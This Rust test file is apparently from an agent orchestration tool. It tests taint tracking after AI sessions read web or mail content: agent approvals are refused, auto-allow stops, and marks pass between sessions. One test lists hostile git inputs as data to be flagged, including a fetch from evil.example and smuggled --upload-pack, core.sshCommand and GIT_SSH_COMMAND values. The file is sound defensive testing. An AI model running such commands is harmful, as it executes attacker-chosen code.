//! After outside content only the owner says yes: an agent's yes to a permission is refused (for what the asking
//! session read and for what the answering one read), its deny still answers, the card adds no rule, and an ACP seat's
//! permission answers stop.
use super::*;
use crate::team::Source;

/// A safe Bash request through the hook, with Claude's session suggestion (so "Allow for this session" is offered).
fn ask(f: &mut Flood) -> String {
    f.core
        .handle(Request::Session(crate::api::SessionReq::Hook {
            id: f.id.clone(),
            event: "PermissionRequest".into(),
            payload: serde_json::json!({"tool_name":"Bash","tool_input":{"command":"ls"},
                "nunchiro_event_id": "e1",
                "permission_suggestions":[{"type":"addRules","behavior":"allow","destination":"session",
                    "rules":[{"toolName":"Bash","ruleContent":"ls"}]}]}),
        }))
        .unwrap();
    // As the server does while the hook waits for its answer and a window is connected.
    f.core.queue.connect(queue::now_ms());
    assert!(f.core.queue.begin_hook("e1", queue::now_ms()));
    pending_ids(f).remove(0)
}
/// A Claude session whose tool calls reach the core, to answer from.
fn answerer(f: &mut Flood, launches: &mut Vec<Launch>) -> crate::grants::Caller {
    let caller = spawn(&mut f.core, launches, None);
    f.core.entries.get_mut(&caller.id).unwrap().meta.kind = AgentKind::Claude;
    caller
}
/// The card as the window reads it: (after reading, the "don't ask again" offer, the projection's taint).
fn shown(f: &mut Flood) -> (Option<Source>, Option<String>, Option<Source>) {
    let Ok(Reply::Snapshot { sessions, asks, .. }) = f
        .core
        .handle(Request::Session(crate::api::SessionReq::List))
    else {
        panic!("no snapshot")
    };
    let item = sessions.iter().find(|s| s.id == f.id).unwrap().pending[0].clone();
    let view = asks.iter().find(|v| v.id == item.id).unwrap();
    (item.after_reading, item.allow_always, view.taint)
}

#[test]
fn after_outside_content_only_the_owner_allows() {
    let mut f = unobserved("taint-answer", PROMPT.as_bytes());
    let mut launches = vec![];
    let (lead, other) = (
        answerer(&mut f, &mut launches),
        answerer(&mut f, &mut launches),
    );
    let project = f.core.entries[&f.id].meta.project.clone();
    f.core
        .handle(Request::Permission(
            crate::api::PermissionReq::PermissionAnswers { project, on: true },
        ))
        .unwrap();
    let item = ask(&mut f);
    let answer = |answer| {
        Request::Approval(crate::api::ApprovalReq::Answer {
            item: item.clone(),
            answer,
            confirmed: true,
        })
    };
    let (yes, no) = (
        answer(queue::Answer::AllowOnce),
        answer(queue::Answer::Deny),
    );
    let refused = Err(crate::grants::AFTER_READING.to_string());
    // Nothing read yet: the agent's yes and the session rule are both there.
    assert_eq!(f.core.check_agent(&lead, &yes), Ok(()));
    let (after, always, taint) = shown(&mut f);
    assert_eq!((after, taint), (None, None));
    assert!(always.is_some(), "the safe request offers a session rule");
    // The answering session read the web: its yes would carry it.
    crate::team::mark_outside(&f.core.home, &lead.id, Source::Web).unwrap();
    assert_eq!(f.core.check_agent(&lead, &yes), refused);
    assert_eq!(f.core.check_agent(&lead, &no), Ok(()));
    assert_eq!(f.core.check_agent(&other, &yes), Ok(()));
    // The asking session read mail: no agent says yes, the card says so calmly and adds no rule.
    crate::team::mark_outside(&f.core.home, &f.id, Source::Mail).unwrap();
    assert_eq!(f.core.check_agent(&other, &yes), refused);
    assert_eq!(f.core.check_agent(&other, &no), Ok(()));
    assert_eq!(
        shown(&mut f),
        (Some(Source::Mail), None, Some(Source::Mail))
    );
    assert!(f.core.handle(answer(queue::Answer::AllowAlways)).is_err());
    // The owner still answers.
    let owner = f.core.handle(yes);
    assert!(matches!(owner, Ok(Reply::Ack)), "{owner:?}");
    drop(launches);
}

/// An ACP seat's permission answers follow its written marks: a clean seat answers, a mark on it or on a run it
/// continues (a resume) stops it, and the pass asks again each time, so a read in the middle of a session stops the next
/// ask's auto-allow. Its own reads are marked from its tool-call stream (`acp::auto_allow_tests`).
#[test]
fn acp_permission_answers_stop_after_outside_content() {
    let home = scratch("taint-acp");
    let mut core = Sessions::open(&home).unwrap();
    let project = fs::canonicalize(&home).unwrap().join("project");
    core.settings
        .permission_answers
        .insert(project.clone(), true);
    let mut meta: Session = serde_json::from_value(serde_json::json!({
        "id": "seat-1", "kind": AgentKind::Acp, "project": project, "cwd": project, "label": "seat",
        "state": SessionState::Running, "agent_session_id": null, "agent_version": null,
        "untested": false, "pid": null, "acp_agent": "opencode",
    }))
    .unwrap();
    let answers = |meta: &Session| {
        super::super::refresh::acp_answers_permissions(&core.settings, &core.home, meta, None)
    };
    assert!(answers(&meta), "a clean ACP seat answers");
    crate::team::mark_outside(&home, "seat-1", Source::Web).unwrap();
    assert!(!answers(&meta), "a read mid-session stops it");
    meta.id = "seat-2".into();
    assert!(answers(&meta));
    crate::team::mark_outside(&home, "seat-0", Source::Mail).unwrap();
    meta.resumed_from = vec!["seat-0".into()];
    assert!(!answers(&meta), "a mark on the run it continues stops it");
    // Memory writes still fail closed for a seat whose reads the core cannot see in full.
    meta.resumed_from.clear();
    assert_eq!(
        super::super::memory::seat_read_outside(&core.home, &core.settings, &meta),
        Some(Source::Tool)
    );
    drop(core);
    let _ = fs::remove_dir_all(home);
}

/// A peer's caller answers a card here by what its own core sent with the call (`machines::Caller::after_reading`): a
/// clean caller allows a clean session's safe request, a caller that read the web does not, and a peer that sends no
/// such field (an older core) fails closed.
#[test]
fn a_peer_caller_allows_by_what_its_core_sent() {
    let mut f = unobserved("taint-peer", PROMPT.as_bytes());
    let project = f.core.entries[&f.id].meta.project.clone();
    // The peer's caller started this session (as a forwarded start records it).
    let caller = crate::grants::Caller {
        id: "peer-lead".into(),
        project: project.clone(),
    };
    f.core.grants.remote.insert(caller.id.clone());
    f.core
        .grants
        .parents
        .insert(f.id.clone(), caller.id.clone());
    let item = ask(&mut f);
    let yes = Request::Approval(crate::api::ApprovalReq::Answer {
        item,
        answer: queue::Answer::AllowOnce,
        confirmed: true,
    });
    let mut from_peer = |reads: Option<serde_json::Value>| {
        let mut sent =
            serde_json::json!({"id": caller.id, "project": project, "permission_answers": true});
        if let Some(reads) = reads {
            sent["after_reading"] = reads;
        }
        let sent: crate::machines::Caller = serde_json::from_value(sent).unwrap();
        f.core.remote.callers.insert(sent.id.clone(), sent);
        f.core.check_remote_agent(&caller, &yes)
    };
    let refused = Err(crate::grants::AFTER_READING.to_string());
    assert_eq!(from_peer(Some(serde_json::Value::Null)), Ok(()));
    assert_eq!(from_peer(Some("web".into())), refused);
    assert_eq!(from_peer(None), refused, "an older peer fails closed");
}

/// Reading or hearing from a clean ACP worker does not fabricate an outside mark on its Claude lead or bounce one back
/// onto the worker on the next prompt; once the worker actually has a written outside mark, both read and hear pass it
/// on to the lead.
#[test]
fn reading_a_clean_acp_worker_keeps_lead_and_worker_clean() {
    let (mut core, mut launches, [lead, _, sub, other]) = family("taint-acp-pass");
    core.entries.get_mut(&lead.id).unwrap().meta.kind = AgentKind::Claude;
    // Started by a clean lead the core sees: a start passes on what the starter read.
    let worker = spawn(&mut core, &mut launches, Some(&lead));
    core.entries.get_mut(&worker.id).unwrap().meta.kind = AgentKind::Acp;
    core.entries.get_mut(&sub.id).unwrap().meta.kind = AgentKind::Codex;
    core.entries.get_mut(&other.id).unwrap().meta.kind = AgentKind::Claude;
    let project = core.entries[&worker.id].meta.project.clone();
    core.handle(Request::Permission(
        crate::api::PermissionReq::PermissionAnswers { project, on: true },
    ))
    .unwrap();
    let msg_from = |from: &str| crate::room::Message {
        id: "m1".into(),
        kind: crate::room::Kind::Message,
        from: from.into(),
        to: lead.id.clone(),
        thread: "t1".into(),
        reply_to: None,
        body: "done".into(),
        created_by: crate::room::By::Agent,
        ts: 1,
        team: None,
        send: None,
        changed_by: None,
        question: None,
        task: None,
    };
    core.pass_outside(
        &lead.id,
        &Request::Session(crate::api::SessionReq::AgentRead {
            id: worker.id.clone(),
            source: "screen".into(),
            lines: 20,
        }),
    );
    core.pass_outside(
        &lead.id,
        &Request::Session(crate::api::SessionReq::AgentGet {
            id: worker.id.clone(),
        }),
    );
    core.hear(&lead.id, &[msg_from(&worker.id)]);
    core.pass_outside(
        &lead.id,
        &Request::Session(crate::api::SessionReq::AgentPrompt {
            id: worker.id.clone(),
            text: "next".into(),
        }),
    );
    let marked = |core: &Sessions, id: &str| crate::team::outside(&core.home, &[id.to_string()]);
    assert_eq!(
        marked(&core, &lead.id),
        None,
        "clean ACP worker never taints lead"
    );
    assert_eq!(
        marked(&core, &worker.id),
        None,
        "clean lead prompt never taints worker"
    );
    assert!(
        super::super::refresh::acp_answers_permissions(
            &core.settings,
            &core.home,
            &core.entries[&worker.id].meta,
            None,
        ),
        "clean ACP worker keeps auto-allow for safe asks like git status"
    );
    assert!(
        crate::outward::kind("Bash", &serde_json::json!({"command": "git status"})).is_none(),
        "git status stays a safe ask"
    );
    // Once the ACP worker actually reads outside content, both read and hear pass that mark on.
    crate::team::mark_outside(&core.home, &worker.id, Source::Web).unwrap();
    core.pass_outside(
        &lead.id,
        &Request::Session(crate::api::SessionReq::AgentRead {
            id: worker.id.clone(),
            source: "screen".into(),
            lines: 20,
        }),
    );
    assert_eq!(marked(&core, &lead.id), Some(Source::Web));
    core.hear(&other.id, &[msg_from(&worker.id)]);
    assert_eq!(marked(&core, &other.id), Some(Source::Web));
    // An opaque non-ACP seat still fails closed when read.
    let opaque_reader = spawn(&mut core, &mut launches, None);
    core.entries.get_mut(&opaque_reader.id).unwrap().meta.kind = AgentKind::Claude;
    core.pass_outside(
        &opaque_reader.id,
        &Request::Session(crate::api::SessionReq::AgentRead {
            id: sub.id.clone(),
            source: "screen".into(),
            lines: 20,
        }),
    );
    assert_eq!(marked(&core, &opaque_reader.id), Some(Source::Tool));
    end_family(core, launches);
}

/// Non-Home coding project seats may run plain named-remote `git fetch`/`git pull` without tainting,
/// while Home seats, unknown sessions, URL/path remotes, unsafe git flags, and journal replay stay
/// strictly fail-closed and consistent across restarts.
#[test]
fn non_home_named_remote_git_sync_keeps_seat_clean_while_home_and_urls_taint() {
    let (mut core, launches, [project_seat, home_seat, url_seat, flag_seat]) =
        family("taint-git-sync");
    core.entries.get_mut(&home_seat.id).unwrap().meta.home_lock = true;

    let hook = |core: &Sessions, id: &str, cmd: &str| {
        core.note_outside(
            id,
            "PreToolUse",
            &serde_json::json!({"tool_name": "Bash", "tool_input": {"command": cmd}}),
        )
        .unwrap();
    };
    let marked = |core: &Sessions, id: &str| crate::team::outside(&core.home, &[id.to_string()]);

    // Non-Home seat: plain named-remote fetch/pull + safe flags + -C <dir> + non-command-position strings stay clean.
    for cmd in [
        "git fetch",
        "git fetch origin",
        "git fetch github main",
        "git fetch --prune --tags origin",
        "git fetch --depth 1 origin main",
        "git fetch --depth=5 --no-recurse-submodules origin refs/heads/main:refs/remotes/origin/main",
        "git fetch --all --prune",
        "git pull",
        "git pull --rebase",
        "git pull --ff-only origin main",
        "git -C /tmp/worktree fetch github main",
        "echo \"git fetch origin\"",
        "nunchiro agent start w --kind claude --prompt 'run git fetch origin'",
    ] {
        hook(&core, &project_seat.id, cmd);
        assert_eq!(
            marked(&core, &project_seat.id),
            None,
            "non-Home seat must stay clean on: {cmd}"
        );
    }

    // Home seat: even plain `git fetch origin` taints.
    hook(&core, &home_seat.id, "git fetch origin");
    assert_eq!(marked(&core, &home_seat.id), Some(Source::Web));

    // Pre-lock Home seat (`home_lock == false`, but cwd inside Home) still fails closed as Home.
    let home_dir = crate::team::Team::open(&core.home).home();
    fs::create_dir_all(&home_dir).unwrap();
    let mut pre_lock_meta = core.entries[&url_seat.id].meta.clone();
    pre_lock_meta.id = "pre-lock-home-seat".into();
    pre_lock_meta.home_lock = false;
    pre_lock_meta.cwd = home_dir.clone();
    core.entries.insert(
        pre_lock_meta.id.clone(),
        super::super::persist::loaded_entry(&core.home, pre_lock_meta),
    );
    hook(&core, "pre-lock-home-seat", "git fetch origin");
    assert_eq!(marked(&core, "pre-lock-home-seat"), Some(Source::Web));

    // Non-Home seat: URL, SCP host:repo, local path, unsafe flags, env overrides, clone/ls-remote/submodule taint.
    for (idx, bad) in [
        "git fetch https://evil.example/repo.git",
        "git fetch git@github.com:org/repo.git",
        "git fetch host:repo",
        "git fetch /tmp/other-repo",
        "git fetch ../other-repo",
        "git fetch ./other-repo",
        "git fetch origin *",
        "git fetch --upload-pack=evil origin",
        "git fetch --upload-pack evil origin",
        "git fetch -u evil origin",
        "git fetch --recurse-submodules origin",
        "git fetch --unknown-flag origin",
        "git -c core.sshCommand=evil fetch origin",
        "git --config-env=core.sshCommand=X fetch origin",
        "git --git-dir=/tmp/g fetch origin",
        "git --work-tree=/tmp/w fetch origin",
        "git --exec-path=/tmp/e fetch origin",
        "GIT_SSH_COMMAND=evil git fetch origin",
        "env GIT_SSH_COMMAND=evil git fetch origin",
        "git clone https://example.com/repo.git",
        "git ls-remote origin",
        "git submodule update --init",
    ]
    .iter()
    .enumerate()
    {
        let probe_id = format!("probe-{idx}-{}", url_seat.id);
        let mut meta = core.entries[&url_seat.id].meta.clone();
        meta.id = probe_id.clone();
        meta.home_lock = false;
        core.entries.insert(
            probe_id.clone(),
            super::super::persist::loaded_entry(&core.home, meta),
        );
        hook(&core, &probe_id, bad);
        assert_eq!(
            marked(&core, &probe_id),
            Some(Source::Web),
            "non-Home seat must taint on: {bad}"
        );
    }

    // Unknown session id fails closed even on plain `git fetch origin`.
    hook(&core, "unknown-seat-id", "git fetch origin");
    assert_eq!(marked(&core, "unknown-seat-id"), Some(Source::Web));

    // Persistence / journal-replay parity on core restart.
    let home = core.home.clone();
    core.entries.get_mut(&flag_seat.id).unwrap().meta.home_lock = true;
    core.save().unwrap();
    let project_id = project_seat.id.clone();
    let home_id = flag_seat.id.clone();
    for (sid, cmd) in [
        (project_id.as_str(), "git fetch origin"),
        (home_id.as_str(), "git fetch origin"),
        ("unknown-replayed-seat", "git fetch origin"),
    ] {
        let ev = crate::queue::journal::Event::new(
            sid.into(),
            "PreToolUse".into(),
            serde_json::json!({"tool_name": "Bash", "tool_input": {"command": cmd}}),
        )
        .unwrap();
        crate::queue::journal::write(&home, &ev).unwrap();
    }
    core.handle(Request::Stop).unwrap();
    drop((core, launches));
    let reopened = Sessions::open(&home).unwrap();
    assert_eq!(
        marked(&reopened, &project_id),
        None,
        "replayed non-Home git fetch origin stays clean"
    );
    assert_eq!(
        marked(&reopened, &home_id),
        Some(Source::Web),
        "replayed Home git fetch origin taints"
    );
    assert_eq!(
        marked(&reopened, "unknown-replayed-seat"),
        Some(Source::Web),
        "replayed unknown seat git fetch origin fails closed"
    );
    end_family(reopened, vec![]);
}

#[test]
fn agent_calls_vault_regression_children() {
    let mut f = unobserved("vault-child", PROMPT.as_bytes());
    let mut launches = vec![];
    let caller = answerer(&mut f, &mut launches);
    std::fs::create_dir_all(f.core.home.join("library/vault/inspect")).unwrap();
    f.core.entries.get_mut(&caller.id).unwrap().meta.skill_seat = Some(crate::api::SkillSeat {
        key: caller.id.clone(),
        reason: "skills".into(),
        hat: None,
        pins: [("inspect".into(), "pin".into())].into(),
        servers: vec![],
    });
    let child = answerer(&mut f, &mut launches);
    f.core.entries.get_mut(&child.id).unwrap().meta.parent = Some(caller.id.clone());
    let proposal=serde_json::from_value(serde_json::json!({"op":"config_propose","proposal":{"key":"team.style","value":"one-plan","why":"test"}})).unwrap();
    let Reply::Text { text: item } = f.core.handle(proposal).unwrap() else {
        panic!()
    };
    let deny = Request::Approval(crate::api::ApprovalReq::Answer {
        item,
        answer: queue::Answer::Deny,
        confirmed: false,
    });
    assert!(f.core.check_agent(&child, &deny).is_err());
    for kind in [AgentKind::Shell, AgentKind::Claude] {
        let start = Request::Session(crate::api::SessionReq::Start {
            session: StartSession::empty(kind, caller.project.clone()),
            folder: None,
            env: Default::default(),
            receipt: None,
        });
        assert!(f.core.check_agent(&caller, &start).is_err());
        assert!(f.core.check_agent(&child, &start).is_err());
        let place = Request::Machine(crate::api::MachineReq::PlaceStart {
            machine: None,
            needs: vec![],
            start: Box::new(start),
        });
        assert!(f.core.check_agent(&caller, &place).is_err());
    }
}

fn vaulted_caller(tag: &str) -> (Flood, Vec<Launch>, crate::grants::Caller) {
    let mut f = unobserved(tag, PROMPT.as_bytes());
    let mut launches = vec![];
    let caller = answerer(&mut f, &mut launches);
    fs::create_dir_all(f.core.home.join("library/vault/inspect")).unwrap();
    f.core.entries.get_mut(&caller.id).unwrap().meta.skill_seat = Some(crate::api::SkillSeat {
        key: caller.id.clone(),
        reason: "skills".into(),
        hat: None,
        pins: [("inspect".into(), "pin".into())].into(),
        servers: vec![],
    });
    (f, launches, caller)
}

#[test]
fn vault_guard_worktree() {
    let (mut f, _launches, caller) = vaulted_caller("vault-worktree");
    let before = f.core.entries.len();
    for operation in ["open", "create", "remove"] {
        let request = Request::Worktree {
            operation: operation.into(),
            project: Some(caller.project.clone()),
            path: None,
            branch: Some("topic".into()),
            base: "HEAD".into(),
            label: String::new(),
            from: None,
            confirm: None,
        };
        assert_eq!(
            f.core
                .worktree_plan(Some(&caller), request)
                .err()
                .as_deref(),
            Some("operation not granted")
        );
    }
    let launch = f.core.launch(StartSession::empty(
        AgentKind::Shell,
        caller.project.clone(),
    ));
    assert_eq!(
        f.core
            .start_granted(&caller, &launch, false)
            .err()
            .as_deref(),
        Some("operation not granted")
    );
    assert_eq!(before, f.core.entries.len());
}

#[test]
fn vault_guard_remote_start() {
    let (f, _launches, caller) = vaulted_caller("vault-remote");
    let start = Request::Session(crate::api::SessionReq::Start {
        session: StartSession::empty(AgentKind::Claude, caller.project.clone()),
        folder: None,
        env: Default::default(),
        receipt: None,
    });
    let remote = Request::Machine(crate::api::MachineReq::Remote {
        machine: "peer".into(),
        user: None,
        request: Box::new(start),
    });
    let std::ops::ControlFlow::Break((machine, request, check)) =
        crate::machines::split_session_remote(&f.core, remote)
    else {
        panic!()
    };
    let token = f.core.entries[&caller.id].token.as_deref().unwrap();
    assert_eq!(
        crate::server::check_session_remote_caller(&f.core, token, &machine, &request, check),
        Err("operation not granted".into())
    );
}

#[test]
fn vault_guard_side_and_failover() {
    let (mut f, mut launches, caller) = vaulted_caller("vault-side");
    let child = answerer(&mut f, &mut launches);
    f.core.entries.get_mut(&child.id).unwrap().meta.parent = Some(caller.id.clone());
    let project = f.core.home.join("project");
    fs::create_dir_all(&project).unwrap();
    let side = |kind| {
        let mut start = StartSession::empty(kind, project.clone());
        start.args = vec![SIDE_CHAT_ARG.into(), child.id.clone()];
        f.core.launch_as(None, start, false)
    };
    let mut launch = side(AgentKind::Claude).unwrap();
    assert!(launch.runtime.vaulted && launch.read_only && launch.no_mcp);
    launch.id = "side".into();
    launch.cwd = project.clone();
    launch.project = project.clone();
    super::super::launch_plan::take_scope(&mut launch).unwrap();
    launch.take_no_mcp_arg();
    super::super::launch_plan::prepare_scope(&mut launch).unwrap();
    launch.resolve_launch_grants().unwrap();
    super::super::launch_plan::apply_scope(&mut launch).unwrap();
    launch.prepare_checkout_keys().unwrap();
    assert!(launch.readonly_sandbox.as_ref().unwrap().no_outbound);
    assert!(side(AgentKind::Codex).unwrap().runtime.vaulted);
    assert!(side(AgentKind::Acp).is_err() && side(AgentKind::Shell).is_err());
    let failover = Request::Session(crate::api::SessionReq::AgentFailover {
        id: child.id.clone(),
        account: None,
        model: None,
    });
    assert_eq!(
        f.core.check_agent(&child, &failover),
        Err("operation not granted".into())
    );
    let meta = &mut f.core.entries.get_mut(&child.id).unwrap().meta;
    meta.agent_session_id = Some("conversation".into());
    meta.ran_mode = Some("manual".into());
    let (replacement, _) = super::super::failover::build_failover_launch_for_test(
        &f.core,
        true,
        None,
        &f.core.entries[&child.id].meta,
        Some(&[]),
        crate::accounts::Agent::Claude,
        "",
        false,
    )
    .unwrap();
    assert!(replacement.runtime.vaulted && replacement.read_only && replacement.no_mcp);
}

/// A tool call that names a conversation the core does not follow is refused, and its outside read is marked all the
/// same: the mark is about what the session read, not about which file tells it.
#[test]
fn a_refused_tool_report_still_marks_its_outside_read() {
    let mut f = unobserved("taint-refused", PROMPT.as_bytes());
    let meta = &mut f.core.entries.get_mut(&f.id).unwrap().meta;
    meta.kind = AgentKind::Claude;
    meta.agent_session_id = Some("00000000-0000-4000-8000-00000000000a".into());
    let report = f
        .core
        .handle(Request::Session(crate::api::SessionReq::Hook {
            id: f.id.clone(),
            event: "PostToolUse".into(),
            payload: serde_json::json!({"tool_name": "WebFetch",
            "tool_input": {"url": "https://example.com"},
            "transcript_path": "/tmp/00000000-0000-4000-8000-00000000000b.jsonl"}),
        }));
    assert!(report.is_err(), "another conversation's file");
    assert_eq!(
        crate::team::outside(&f.core.home, &[f.id.clone()]),
        Some(Source::Web)
    );
}

/// The same when the core cannot save at that moment: the steps before the report's own fail, and the mark stands.
#[test]
fn a_failed_save_before_a_tool_report_does_not_lose_its_outside_read() {
    let mut f = unobserved("taint-unsaved", PROMPT.as_bytes());
    f.core.entries.get_mut(&f.id).unwrap().meta.kind = AgentKind::Claude;
    let file = f.core.home.join("sessions.json");
    let _ = fs::remove_file(&file);
    fs::create_dir_all(file.join("in-the-way")).unwrap();
    f.core
        .unsaved
        .store(true, std::sync::atomic::Ordering::SeqCst);
    let report = f
        .core
        .handle(Request::Session(crate::api::SessionReq::Hook {
            id: f.id.clone(),
            event: "PostToolUse".into(),
            payload: serde_json::json!({"tool_name": "WebFetch",
            "tool_input": {"url": "https://example.com"}}),
        }));
    assert!(report.is_err(), "the save failed");
    let marked = crate::team::outside(&f.core.home, &[f.id.clone()]);
    fs::remove_dir_all(&file).unwrap();
    assert_eq!(marked, Some(Source::Web));
}

/// A lead that read nothing from outside, and a worker that it started.
fn clean_pair(name: &str) -> (Sessions, Vec<Launch>, [crate::grants::Caller; 2]) {
    let (mut core, mut launches, [lead, ..]) = family(name);
    core.entries.get_mut(&lead.id).unwrap().meta.kind = AgentKind::Claude;
    let worker = spawn(&mut core, &mut launches, Some(&lead));
    core.entries.get_mut(&worker.id).unwrap().meta.kind = AgentKind::Claude;
    (core, launches, [lead, worker])
}
fn output_of(id: &str) -> Request {
    Request::Session(crate::api::SessionReq::Read {
        id: id.into(),
        after: 0,
    })
}
fn mark_of(core: &Sessions, id: &String) -> Option<Source> {
    crate::team::outside(&core.home, std::slice::from_ref(id))
}

#[test]
fn an_agent_that_reads_the_output_of_a_marked_session_takes_its_mark() {
    let (mut core, launches, [lead, worker]) = clean_pair("taint-read-output");
    crate::team::mark_outside(&core.home, &worker.id, Source::Web).unwrap();
    // The window reads the same output, and that marks nobody.
    core.handle(output_of(&worker.id)).unwrap();
    assert_eq!(mark_of(&core, &lead.id), None);
    core.handle_agent(&lead, output_of(&worker.id)).unwrap();
    assert_eq!(mark_of(&core, &lead.id), Some(Source::Web));
    end_family(core, launches);
}

#[test]
fn an_agent_that_reads_the_output_of_an_unmarked_session_stays_unmarked() {
    let (mut core, launches, [lead, worker]) = clean_pair("taint-read-clean-output");
    core.handle_agent(&lead, output_of(&worker.id)).unwrap();
    assert_eq!(mark_of(&core, &lead.id), None);
    assert_eq!(mark_of(&core, &worker.id), None);
    end_family(core, launches);
}

#[test]
fn a_read_that_finds_no_session_marks_nobody() {
    let (mut core, launches, [lead, worker]) = clean_pair("taint-read-none");
    let gone = || "no-such-session".to_string();
    for read in [
        output_of(&gone()),
        Request::Session(crate::api::SessionReq::AgentRead {
            id: gone(),
            source: "screen".into(),
            lines: 20,
        }),
        Request::Session(crate::api::SessionReq::AgentGet { id: gone() }),
    ] {
        assert!(core.handle_agent(&lead, read.clone()).is_err());
        assert_eq!(mark_of(&core, &lead.id), None, "{read:?}");
    }
    // A session that is there and whose tool calls the core cannot see still counts as one that read a tool's results.
    core.entries.get_mut(&worker.id).unwrap().meta.kind = AgentKind::Codex;
    core.pass_outside(&lead.id, &output_of(&worker.id));
    assert_eq!(mark_of(&core, &lead.id), Some(Source::Tool));
    end_family(core, launches);
}
